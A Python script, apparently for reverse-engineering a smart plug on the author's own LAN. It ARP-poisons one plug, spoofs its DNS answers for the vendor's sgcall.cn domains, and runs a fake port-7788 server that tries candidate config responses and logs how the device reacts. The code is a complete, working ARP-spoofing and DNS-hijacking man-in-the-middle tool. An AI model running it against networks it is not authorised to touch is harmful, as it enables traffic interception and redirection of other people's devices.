# -*- coding: utf-8 -*-
"""
设备 7788 configinfonew 配置响应探测（T6 黑盒 / 只读）
====================================================
目的：设备配网后每 6 秒向 smartplug.sgcall.cn:7788 发
  GET /web/configinfonew?devID=..&sID=..&sign=..&ver=..
回最小 `200 {}` 时设备不买账，仍每 6s 重连（必读_临时网关观察...md 第四轮）。

本脚本复用已验证安全的「只骗插座一台」骨架（单播 ARP + DNS 抢答 + 临时 IP 转发
+ finally 还原），对每一次 configinfonew 请求回**候选响应体**，并观察设备行为是否变化：
  - 是否停止 6s 重连（可能「配置被接受」）
  - 是否发起新连接 / 新端口（可能进入长连接或心跳）
  - 是否请求新路径（可能拉取开关/状态接口）

⚠️ 安全约束（route 1 定义 + 用户 D5 规则）：
  - 全程**只读试探**：只回「配置响应体」，**绝不发送任何开关控制指令**。
  - 候选体均为中性配置值，不含 switch/on/off 之类的命令字段。
  - 若怀疑写入 flash，可随时断电复位插座（复位=重新配网）。
  - 真实下发开关前必须先空载验证，本脚本不负责下发。

用法（管理员 PowerShell）：
  E:\\programdata\\anaconda3\\python.exe 设备7788配置响应探测.py --selftest
  E:\\programdata\\anaconda3\\python.exe 设备7788配置响应探测.py --minutes 4 --rotate-sec 18
  E:\\programdata\\anaconda3\\python.exe 设备7788配置响应探测.py --minutes 2 --body '{"status":0}'
"""
import argparse, datetime, os, socket, subprocess, sys, threading, time, traceback

HERE = os.path.dirname(os.path.abspath(__file__))
PLUG_IP = "<PLUG_IP_1>"
PLUG_MAC = "<PLUG_MAC_1>"
GW_IP = "<LAN_IP>"
GW_MAC = "00:bb:1c:61:fc:d8"
LOCAL_IP = "<HOST_IP>"
LOCAL_MAC = "4c:1d:96:6e:1c:84"
IFINDEX = 19
TARGET_DOMAINS = ("smartplug.sgcall.cn", "zdsh.sgcall.cn",
                  "www.zdsh.sgcall.cn", "gdt.a-box.com.cn", "a-box.com.cn", "sgcall.cn")

# 候选配置响应体（中性，非命令）。按顺序轮询。
DEFAULT_CANDIDATES = [
    "{}",
    "OK",
    '{"status":0}',
    '{"code":0,"msg":"ok"}',
    '{"ip":"<HOST_IP>","port":9527}',
    '{"server":"<HOST_IP>","port":7193}',
    '{"heartbeat":30}',
    "1",
]

events = []
lock = threading.Lock()
stop = threading.Event()

# 候选轮换状态
STATE = {"idx": 0, "candidates": list(DEFAULT_CANDIDATES),
         "rotate_sec": 18, "fixed": None, "last_switch": 0,
         "config_req_times": [], "new_ports": set(), "new_paths": set()}


def log(s):
    line = "[%s] %s" % (datetime.datetime.now().strftime("%H:%M:%S"), s)
    with lock:
        events.append(line)
    print(line, flush=True)


def resolve_gw_mac():
    try:
        r = subprocess.run(["arp", "-a"], capture_output=True, timeout=10)
        txt = (r.stdout or b"").decode("gbk", "replace")
        import re
        m = re.search(re.escape(GW_IP) + r"\s+([0-9a-fA-F]{2}(?:-[0-9a-fA-F]{2}){5})", txt)
        if m:
            return m.group(1).lower().replace("-", ":")
    except Exception:
        pass
    return GW_MAC


def forwarding(on):
    val = "enabled" if on else "disabled"
    try:
        r = subprocess.run(["netsh", "interface", "ipv4", "set", "interface",
                            str(IFINDEX), "forwarding=" + val],
                           capture_output=True, timeout=20)
        return r.returncode == 0
    except Exception as e:
        log("⚠️ 设置 IP 转发失败: %s" % e)
        return False


def current_forwarding():
    try:
        r = subprocess.run(["netsh", "interface", "ipv4", "show", "interface", str(IFINDEX)],
                           capture_output=True, timeout=20)
        t = (r.stdout or b"").decode("gbk", "replace")
        import re
        m = re.search(r"Forwarding\s*:\s*(\w+)", t, re.I)
        return "enabled" if (m and m.group(1).lower() == "enabled") else "disabled"
    except Exception:
        return "disabled"


def check_deps():
    try:
        from scapy.all import (Ether, ARP, IP, UDP, TCP, Raw, DNS, DNSQR,
                               DNSRR, sendp, sniff, conf, get_if_list)
        ifaces = get_if_list()
        if not ifaces:
            print("❌ scapy 已装但找不到接口（Npcap 未启动？）")
            return None
        return dict(Ether=Ether, ARP=ARP, IP=IP, UDP=UDP, TCP=TCP, Raw=Raw,
                    DNS=DNS, DNSQR=DNSQR, DNSRR=DNSRR, sendp=sendp,
                    sniff=sniff, conf=conf, ifaces=ifaces)
    except ImportError:
        print("❌ 缺 scapy：pip install scapy + 装 Npcap")
        return None


def pick_iface(S):
    try:
        for ni in S["conf"].ifaces.values():
            desc = "%s %s" % (getattr(ni, "description", "") or "", getattr(ni, "name", "") or "")
            if any(k in desc for k in ("AX200", "WLAN", "Wi-Fi", "无线")):
                return getattr(ni, "name", str(ni))
    except Exception:
        pass
    return S["conf"].iface or S["ifaces"][0]


def make_poison(S, gw_mac):
    return (S["Ether"](dst=PLUG_MAC, src=LOCAL_MAC) /
            S["ARP"](op=2, psrc=GW_IP, pdst=PLUG_IP, hwsrc=LOCAL_MAC, hwdst=PLUG_MAC))


def make_restore(S, gw_mac):
    return (S["Ether"](dst=PLUG_MAC, src=gw_mac) /
            S["ARP"](op=2, psrc=GW_IP, pdst=PLUG_IP, hwsrc=gw_mac, hwdst=PLUG_MAC))


def poison_loop(S, iface, gw_mac):
    pkt = make_poison(S, gw_mac)
    n = 0
    while not stop.is_set():
        try:
            S["sendp"](pkt, iface=iface, verbose=False)
            n += 1
            if n == 1 or n % 15 == 0:
                log("已发单播 ARP 应答 %d 次（仅 dst=%s）" % (n, PLUG_MAC))
        except Exception as e:
            log("⚠️ ARP 发送失败: %s" % e)
            break
        stop.wait(2.0)


def restore(S, iface, gw_mac):
    try:
        S["sendp"](make_restore(S, gw_mac), iface=iface, count=5, inter=0.2, verbose=False)
        log("✅ 已发 5 个恢复 ARP（真网关 %s）" % gw_mac)
    except Exception as e:
        log("⚠️ 恢复 ARP 失败: %s" % e)


def current_body():
    if STATE["fixed"] is not None:
        return STATE["fixed"]
    cands = STATE["candidates"]
    return cands[STATE["idx"] % len(cands)]


def start_7788(on_cfg):
    """7788 假服务器：对每个 configinfonew 请求回当前候选体，记录设备反应。"""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        s.bind(("0.0.0.0", 7788))
        s.listen(16)
        s.settimeout(1.0)
        log("✅ 7788 假服务器监听 0.0.0.0")
    except Exception as e:
        log("⚠️ 7788 监听失败: %s" % e)
        return

    def handle(c):
        c.settimeout(2.0)
        try:
            data = b""
            while len(data) < 4096:
                try:
                    d = c.recv(4096)
                except socket.timeout:
                    break
                except OSError:
                    break
                if not d:
                    break
                data += d
                if b"\r\n\r\n" in data and len(data) > 180:
                    break
            if not data:
                return
            txt = data.decode("utf-8", "replace")
            body = current_body()
            STATE["config_req_times"].append(time.time())
            log("★★★ configinfonew 请求 <- %s 候选体=%r" % (PLUG_IP, body))
            log("     请求前120字节: %r" % txt[:120])
            # 回报文首行 + 候选体
            resp = ("HTTP/1.0 200 OK\r\nContent-Type: text/plain\r\n"
                    "Content-Length: %d\r\nConnection: close\r\n\r\n%s" %
                    (len(body.encode("utf-8")), body)).encode("utf-8")
            try:
                c.sendall(resp)
                log("     -> 已回候选体(%d字节): %r" % (len(body), body[:80]))
            except Exception as e:
                log("     ⚠️ 回包失败: %s" % e)
        finally:
            try:
                c.close()
            except Exception:
                pass

    def loop():
        while not stop.is_set():
            try:
                c, addr = s.accept()
            except (socket.timeout, OSError):
                continue
            threading.Thread(target=handle, args=(c,), daemon=True).start()

    threading.Thread(target=loop, daemon=True).start()


def rotate_daemon():
    """按 rotate_sec 轮询候选体；检测「停止重连」行为。"""
    last_idx = -1
    while not stop.is_set():
        time.sleep(1.0)
        if STATE["fixed"] is not None:
            continue
        now = time.time()
        if now - STATE["last_switch"] >= STATE["rotate_sec"]:
            STATE["idx"] += 1
            STATE["last_switch"] = now
            log("⟳ 轮换候选 -> #%d %r" % (STATE["idx"] % len(STATE["candidates"]),
                                          STATE["candidates"][STATE["idx"] % len(STATE["candidates"])]))
        # 行为检测：若距上次 configinfonew 请求 > 15s，可能该候选被接受
        if STATE["config_req_times"]:
            gap = now - STATE["config_req_times"][-1]
            if gap > 15 and last_idx != STATE["idx"]:
                log("★行为变化：候选 #%d %r 后设备停止 6s 重连（可能配置被接受）" %
                    ((STATE["idx"] - 1) % len(STATE["candidates"]),
                     STATE["candidates"][(STATE["idx"] - 1) % len(STATE["candidates"])]))
                last_idx = STATE["idx"]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--minutes", type=int, default=4)
    ap.add_argument("--rotate-sec", type=int, default=18)
    ap.add_argument("--body", default="", help="固定回这个响应体（不轮询）")
    ap.add_argument("--candidates", default="", help="自定义候选体，用 | 分隔")
    ap.add_argument("--selftest", action="store_true")
    args = ap.parse_args()

    log("=" * 78)
    log(" 设备 7788 configinfonew 响应探测（T6 黑盒/只读）")
    log("=" * 78)

    S = check_deps()
    if S is None:
        return 1
    if args.selftest:
        log("=== SELFTEST：验证 scapy/Npcap 二层收发（不投毒、不改转发）===")
        iface = pick_iface(S)
        try:
            pkts = S["sniff"](iface=iface, timeout=2, store=True, count=3)
            log("✅ 被动抓包 2s -> %d 包" % len(pkts))
        except Exception as e:
            log("❌ sniff 失败: %s" % e)
            return 1
        return 0

    if args.body:
        STATE["fixed"] = args.body
        log("固定响应体: %r" % args.body)
    elif args.candidates:
        STATE["candidates"] = args.candidates.split("|")
        log("自定义候选: %s" % STATE["candidates"])
    else:
        STATE["candidates"] = list(DEFAULT_CANDIDATES)
        log("默认候选(%d): %s" % (len(STATE["candidates"]), STATE["candidates"]))
    STATE["rotate_sec"] = args.rotate_sec
    STATE["last_switch"] = time.time()

    start_7788(None)
    threading.Thread(target=rotate_daemon, daemon=True).start()

    gw_mac = resolve_gw_mac()
    iface = pick_iface(S)
    log("真网关 MAC=%s | 接口=%s | 本机 %s/%s" % (gw_mac, iface, LOCAL_IP, LOCAL_MAC))

    orig_fwd = current_forwarding()
    if not forwarding(True):
        log("❌ 无法开 IP 转发，放弃")
        return 1

    DNS = S["DNS"]; DNSQR = S["DNSQR"]; DNSRR = S["DNSRR"]
    IP = S["IP"]; UDP = S["UDP"]; TCP = S["TCP"]; Raw = S["Raw"]

    def on_pkt(pkt):
        if not pkt.haslayer(IP):
            return
        ip = pkt[IP]
        if ip.src != PLUG_IP and ip.dst != PLUG_IP:
            return
        if pkt.haslayer(DNS):
            dns = pkt[DNS]
            try:
                if dns.qr == 0 and pkt.haslayer(DNSQR):
                    q = pkt[DNSQR].qname.decode("utf-8", "ignore").rstrip(".")
                    log("★DNS查询 %s->%s q=%s" % (ip.src, ip.dst, q))
                    if q and any(d in q.lower() for d in TARGET_DOMAINS) and ip.src == PLUG_IP:
                        resp = (S["Ether"](dst=PLUG_MAC, src=LOCAL_MAC) /
                                IP(src=ip.dst, dst=ip.src) /
                                UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) /
                                DNS(id=dns.id, qr=1, aa=1, qd=dns.qd,
                                    an=DNSRR(rrname=pkt[DNSQR].qname, type="A", ttl=60,
                                             rdata=LOCAL_IP)))
                        S["sendp"](resp, iface=iface, verbose=False)
                        log("  ★DNS 抢答 %s -> %s" % (q, LOCAL_IP))
            except Exception as e:
                log("  DNS 异常: %s" % e)
            return
        if pkt.haslayer(TCP):
            dport = pkt[TCP].dport
            sport = pkt[TCP].sport
            flags = str(pkt[TCP].flags)
            if ip.src == PLUG_IP and dport not in (53, 7788) and flags == "S":
                STATE["new_ports"].add(dport)
                log("★设备发起新连接 dport=%d（可能进入长连接/心跳）" % dport)
            if pkt.haslayer(Raw):
                payload = bytes(pkt[Raw].load)
                if b"GET " in payload and b"/web/configinfonew" not in payload:
                    p = payload.split(b" ")[1].decode("utf-8", "ignore")
                    if p not in STATE["new_paths"]:
                        STATE["new_paths"].add(p)
                        log("★设备请求新路径: %s" % p)
            direction = "★出站" if ip.src == PLUG_IP else "  ←入站"
            log("%s TCP %s:%s->%s:%s flags=%s" %
                (direction, ip.src, sport, ip.dst, dport, flags))

    t = threading.Thread(target=poison_loop, args=(S, iface, gw_mac), daemon=True)
    t.start()
    time.sleep(1.0)
    log(">>> 抓包 %d 分钟，DNS 抢答已开，7788 候选轮询中..." % args.minutes)
    try:
        S["sniff"](iface=iface, filter="host %s" % PLUG_IP, prn=on_pkt,
                   store=False, timeout=args.minutes * 60)
    except Exception as e:
        log("⚠️ 抓包异常: %s" % e)
    finally:
        log("<<< 结束，开始恢复")
        stop.set()
        t.join(timeout=3)
        restore(S, iface, gw_mac)
        forwarding(orig_fwd == "enabled")
        report = [
            "=" * 78, " 设备 7788 探测报告 %s" % datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "=" * 78,
            " 候选体: %s" % (STATE["candidates"] if STATE["fixed"] is None else ["固定:" + STATE["fixed"]]),
            " configinfonew 请求次数: %d" % len(STATE["config_req_times"]),
            " 观察到新端口(非53/7788): %s" % (sorted(STATE["new_ports"]) or "无"),
            " 观察到新路径: %s" % (sorted(STATE["new_paths"]) or "无"),
            " 已恢复: 5 ARP + IP 转发=%s" % orig_fwd,
            " 判读: 若『停止重连』或『新端口/新路径』出现，对应候选可能生效，需进一步定点复现。",
            "",
        ] + events + ["=" * 78]
        path = os.path.join(HERE, "设备7788探测_最新.txt")
        with open(path, "w", encoding="utf-8-sig") as f:
            f.write("\n".join(report) + "\n")
        print("\n  TXT: %s" % path)
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\n  用户中断")
        sys.exit(1)
    except Exception:
        traceback.print_exc()
        sys.exit(1)
